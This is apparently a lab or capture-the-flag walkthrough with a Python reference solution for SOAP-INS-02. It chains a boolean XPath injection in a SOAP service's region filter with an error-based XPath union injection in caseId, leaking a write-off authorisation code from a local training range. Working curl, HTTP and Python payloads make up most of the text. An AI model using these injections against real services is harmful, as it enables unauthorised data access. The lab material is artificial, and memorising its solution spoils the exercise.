# SOAP-INS-02 · Credit control escalation to a write-off authorisation

**Goal:** read the per-reset code of the Credit Committee's write-off authorisation.
**Engine:** JDK 21.0.13 JAXP, XPath 1.0. **API:** `POST http://127.0.0.1:8780/soap/CreditControl` (SOAP 1.1, an analyst's bearer
token), found through the Credit control page.
**Chain:** a page only analysts see (way in) → basic injection in the overdue list (SOAP) → the escalated
account's credit file (page) → error-based injection in the escalation summary (SOAP).

1. **Way in.** Sign in to the portal as `leo.martins` (analytics team) and open **Customers → Credit control**
   (`/customers/credit-control`); other employees get 403 there and do not see the menu entry.

   ```bash
   CSRF=$(curl -s -c jar -b jar http://127.0.0.1:8780/login | sed -nE 's/.*name="csrf_token" value="([^"]+)".*/\1/p')
   curl -s -c jar -b jar -o /dev/null --data-urlencode username=leo.martins --data-urlencode 'password=NexaCorp!2026' \
        --data-urlencode "csrf_token=$CSRF" http://127.0.0.1:8780/login
   ```

   ```bash
   curl -s -b jar http://127.0.0.1:8780/customers/credit-control
   ```

   The page lists 40 overdue accounts by region and says "With the Credit Committee: 2 accounts. Escalated accounts
   are managed by the committee and are not listed here." Its **Collections system** panel links
   `/soap/CreditControl?wsdl`, a service `/developers/soap` does not list. The WSDL describes
   `ListOverdueAccounts(region)` ("Accounts escalated to the Credit Committee are left out"; each account may carry
   a `caseId`) and `GetEscalationSummary(caseId, creditRef)` ("The credit review reference of the customer account
   on the case, as shown in its credit file"). Get an API token for `leo.martins`:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' \
        --data '<tokenRequest><username>leo.martins</username><password>NexaCorp!2026</password></tokenRequest>' \
        http://127.0.0.1:8780/api/auth/token | grep -o 'token="[^"]*"' | cut -d'"' -f2)
   ```

2. **Basic injection.** List the overdue accounts of a region:

   ```http
   POST /soap/CreditControl HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:creditcontrol:2024#ListOverdueAccounts"
   Authorization: Bearer <token>

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:cc="urn:nexacorp:creditcontrol:2024">
     <soap:Body><cc:ListOverdueAccounts><cc:region>EMEA</cc:region></cc:ListOverdueAccounts></soap:Body>
   </soap:Envelope>
   ```

   ```bash
   cc() { curl -s http://127.0.0.1:8780/soap/CreditControl -H 'Content-Type: text/xml; charset=utf-8' \
        -H "SOAPAction: \"urn:nexacorp:creditcontrol:2024#$1\"" -H "Authorization: Bearer $TOKEN" \
        --data-binary "<soap:Envelope xmlns:soap=\"http://schemas.xmlsoap.org/soap/envelope/\"><soap:Body><cc:$1 xmlns:cc=\"urn:nexacorp:creditcontrol:2024\">$2</cc:$1></soap:Body></soap:Envelope>"; echo; }
   cc ListOverdueAccounts '<cc:region>EMEA</cc:region>'
   ```

   Twelve accounts, none with a `caseId`. `EMEA'` gives the generic fault "The overdue accounts could not be
   listed.": the region is a quoted literal, and it is the filter that keeps escalated accounts out. Close it and
   make the condition always true:

   ```http
   POST /soap/CreditControl HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:creditcontrol:2024#ListOverdueAccounts"
   Authorization: Bearer <token>

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:cc="urn:nexacorp:creditcontrol:2024">
     <soap:Body><cc:ListOverdueAccounts><cc:region>x' or 'a'='a' or 'a'='</cc:region></cc:ListOverdueAccounts></soap:Body>
   </soap:Envelope>
   ```

   ```bash
   cc ListOverdueAccounts "<cc:region>x' or 'a'='a' or 'a'='</cc:region>"
   ```

   The predicate becomes `[@region='x' or 'a'='a' or 'a'='' and @stage!='escalated']`: `<cc:count>42</cc:count>`,
   with two accounts at stage `escalated`: `C-20555` (Marlowe Trading Co, `<cc:caseId>CC-2026-0412</cc:caseId>`)
   and `C-20602` (Orion Freight Brokers Ltd, `<cc:caseId>CC-2026-0419</cc:caseId>`).
3. **The credit file.** `GetEscalationSummary` with a case number and a made-up reference gives "The credit
   reference does not match the account on this case." (ten wrong references per five minutes, so guessing is no
   way through). Each account's credit file is on the Credit control page:

   ```bash
   curl -s -b jar http://127.0.0.1:8780/customers/credit-control/C-20602
   ```

   It shows the account's credit review: reference `CR-2026-048`, under review. Now the summary works:

   ```http
   POST /soap/CreditControl HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:creditcontrol:2024#GetEscalationSummary"
   Authorization: Bearer <token>

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:cc="urn:nexacorp:creditcontrol:2024">
     <soap:Body><cc:GetEscalationSummary><cc:caseId>CC-2026-0419</cc:caseId><cc:creditRef>CR-2026-048</cc:creditRef></cc:GetEscalationSummary></soap:Body>
   </soap:Envelope>
   ```

   ```bash
   cc GetEscalationSummary '<cc:caseId>CC-2026-0419</cc:caseId><cc:creditRef>CR-2026-048</cc:creditRef>'
   ```

   The answer has the exposure (`<cc:exposure currency="EUR">7959.43</cc:exposure>`), the recommendation
   (`write-off`) and `<cc:writeOff approved="2026-11-26" approvedBy="Credit Committee" status="authorised"/>`, but
   not the authorisation's code.
4. **Error-based.** `0419` gives "caseId is a collection case number such as CC-2026-0007.", but `CC-2026-0419x`
   is accepted (the exposure is then empty): only the start of caseId is checked. Add a quote:
   `CC-2026-0419'` gives a `soap:Server` fault whose detail is
   `<cc:QueryFault><cc:exception>javax.xml.transform.TransformerException</cc:exception><cc:message>misquoted
   literal... expected single quote!</cc:message></cc:QueryFault>`. The rest of caseId reaches the exposure query,
   `/crm/credit-control/cases/case[@id='<caseId>']/exposure/invoice/@amount`, and each selected node is read as an
   amount. Make the case match nothing and add the authorisation's code with a union:

   ```http
   POST /soap/CreditControl HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:creditcontrol:2024#GetEscalationSummary"
   Authorization: Bearer <token>

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:cc="urn:nexacorp:creditcontrol:2024">
     <soap:Body><cc:GetEscalationSummary><cc:caseId>CC-2026-0419' and 1=0] | /crm/credit-control/writeoffs/authorisation/@code | /x[@y='</cc:caseId><cc:creditRef>CR-2026-048</cc:creditRef></cc:GetEscalationSummary></soap:Body>
   </soap:Envelope>
   ```

   ```bash
   cc GetEscalationSummary "<cc:caseId>CC-2026-0419' and 1=0] | /crm/credit-control/writeoffs/authorisation/@code | /x[@y='</cc:caseId><cc:creditRef>CR-2026-048</cc:creditRef>"
   ```

   The query selects only the code, which is not an amount, and the fault detail quotes it:
   `<cc:AmountConversionFault><cc:value>WOA-…</cc:value><cc:exception>java.lang.NumberFormatException</cc:exception>…`.
   That is the authorisation; the lab is solved. (Case CC-2026-0412 with CR-2026-098 works the same way.)
5. The patched build accepts only the four regions and binds the region (step 2 gets "region is UKI, EMEA, NA or
   APAC."), accepts only a whole case number and binds it, and its faults carry no detail.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""SOAP-INS-02 · Credit control escalation to a write-off authorisation. Reference solution.

Chain: the Credit control page (analysts only) links a SOAP service; its overdue-accounts list is widened to show
the accounts escalated to the Credit Committee with their case numbers (basic injection); an escalated account's
credit file gives its credit review reference; with both, the escalation summary's fault detail returns the
Credit Committee's write-off authorisation (error-based injection).
Python 3 standard library only. Usage: python3 solution.py --url http://127.0.0.1:8780 --password '<password>'
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

ANALYST = "leo.martins"
SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"
# The authorisation's code, as the objective names it (/crm/credit-control/writeoffs/authorisation/@code).
TARGET = "/crm/credit-control/writeoffs/authorisation/@code"


def log(message):
    print(message, file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": "SOAP-INS-02", **fields}))
    sys.exit(0 if ok else 1)


def esc(text):
    return text.replace("&", "&amp;").replace("<", "&lt;")


class Portal:
    def __init__(self, base, password):
        self.base = base.rstrip("/")
        self.password = password
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def http(self, path, data=None, headers=None):
        req = urllib.request.Request(self.base + path, data=data, headers=headers or {},
                                     method="POST" if data is not None else "GET")
        try:
            with self.opener.open(req, timeout=30) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    def sign_in(self, username):
        status, page = self.http("/login")
        csrf = re.search(r'name="csrf_token" value="([^"]+)"', page)
        if not csrf:
            finish(False, reason=f"no sign-in form (HTTP {status})")
        form = urllib.parse.urlencode({"username": username, "password": self.password,
                                       "csrf_token": csrf.group(1)}).encode()
        status, page = self.http("/login", form, {"Content-Type": "application/x-www-form-urlencoded"})
        if status != 200 or 'name="password"' in page:
            finish(False, reason=f"could not sign in as {username}")

    def api_token(self, username):
        body = (f"<tokenRequest><username>{username}</username><password>{esc(self.password)}</password>"
                "<name>collections</name></tokenRequest>").encode()
        status, text = self.http("/api/auth/token", body, {"Content-Type": "application/xml"})
        token = re.search(r'token="([^"]+)"', text)
        if status != 200 or not token:
            finish(False, reason=f"could not get an API token for {username} (HTTP {status})")
        return token.group(1)


class Service:
    """A SOAP 1.1 service described by its WSDL."""

    def __init__(self, portal, address, wsdl, token):
        self.portal, self.address, self.token = portal, address, token
        self.ns = re.search(r'targetNamespace="([^"]+)"', wsdl).group(1)
        self.actions = {name: action for action, name in re.findall(r'soapAction="([^"#]+#(\w+))"', wsdl)}

    def call(self, operation, fields):
        inner = "".join(f"<cc:{k}>{esc(v)}</cc:{k}>" for k, v in fields.items())
        envelope = (f'<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="{SOAP11}"><soap:Body>'
                    f'<cc:{operation} xmlns:cc="{self.ns}">{inner}</cc:{operation}></soap:Body></soap:Envelope>')
        return self.portal.http(self.address, envelope.encode(),
                                {"Content-Type": "text/xml; charset=utf-8",
                                 "SOAPAction": f'"{self.actions[operation]}"',
                                 "Authorization": f"Bearer {self.token}"})[1]


def fault(text):
    found = re.search(r"<faultstring>(.*?)</faultstring>", text, re.S)
    return found.group(1) if found else ""


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--url", default="http://127.0.0.1:8780")
    ap.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = ap.parse_args()
    if not args.password:
        print("Give the lab account password with --password or LAB_ACCOUNT_PASSWORD.", file=sys.stderr)
        sys.exit(2)
    portal = Portal(args.url, args.password)

    # 1. Way in: the Credit control page, which only analysts see, links the collections system's SOAP service.
    portal.sign_in(ANALYST)
    status, page = portal.http("/customers/credit-control")
    link = re.search(r'href="(/soap/[A-Za-z]+)\?wsdl"', page)
    if status != 200 or not link:
        finish(False, reason=f"the Credit control page does not link a service (HTTP {status})")
    address = link.group(1)
    status, wsdl = portal.http(address + "?wsdl")
    service = Service(portal, address, wsdl, portal.api_token(ANALYST))
    log(f"way in: {address} with {sorted(service.actions)}")

    # 2. Basic injection: the region closes its literal; escalated accounts and their case numbers appear.
    normal = service.call("ListOverdueAccounts", {"region": "UKI"})
    widened = service.call("ListOverdueAccounts", {"region": "x' or 'a'='a' or 'a'='"})
    cases = re.findall(r'<cc:account customerId="(C-\d{5})">(?:(?!</cc:account>).)*?<cc:caseId>([^<]+)</cc:caseId>',
                       widened, re.S)
    log(f"UKI: {re.search(r'<cc:count>(\d+)', normal).group(1) if '<cc:count>' in normal else fault(normal)}; "
        f"widened: {re.search(r'<cc:count>(\d+)', widened).group(1) if '<cc:count>' in widened else fault(widened)}")
    if not cases:
        finish(False, reason="the region filter cannot be widened (" + (fault(widened) or "no escalated accounts")
               + "): the injection is blocked")
    log(f"escalated accounts: {cases}")

    # 3. Page: the escalated account's credit file gives its credit review reference.
    customer, case = cases[-1]
    status, credit_file = portal.http(f"/customers/credit-control/{customer}")
    reference = re.search(r'<dt>Reference</dt><dd class="mono">([^<]+)</dd>', credit_file)
    if status != 200 or not reference:
        finish(False, reason=f"no credit review reference in the credit file of {customer}")
    reference = reference.group(1).strip()
    log(f"{customer}: case {case}, credit review {reference}")
    summary = service.call("GetEscalationSummary", {"caseId": case, "creditRef": reference})
    if "<cc:GetEscalationSummaryResponse" not in summary:
        finish(False, reason="the escalation summary refused the case: " + fault(summary))

    # 4. Error-based: after the case number, the rest of caseId reaches the exposure query; a quote shows JAXP's
    #    message, and a union whose node is not an amount is quoted in the AmountConversionFault.
    quote = service.call("GetEscalationSummary", {"caseId": case + "'", "creditRef": reference})
    log("quote: " + (re.search(r"<cc:message>([^<]*)", quote).group(1) if "<cc:message>" in quote else fault(quote)))
    payload = f"{case}' and 1=0] | {TARGET} | /x[@y='"
    leaked = service.call("GetEscalationSummary", {"caseId": payload, "creditRef": reference})
    value = re.search(r"<cc:value>([^<]+)</cc:value>", leaked)
    if not value:
        finish(False, reason="no value in the fault detail: " + (fault(leaked) or leaked[:200]))
    finish(True, case=case, credit_review=reference, writeoff_authorisation=value.group(1))


if __name__ == "__main__":
    main()
```
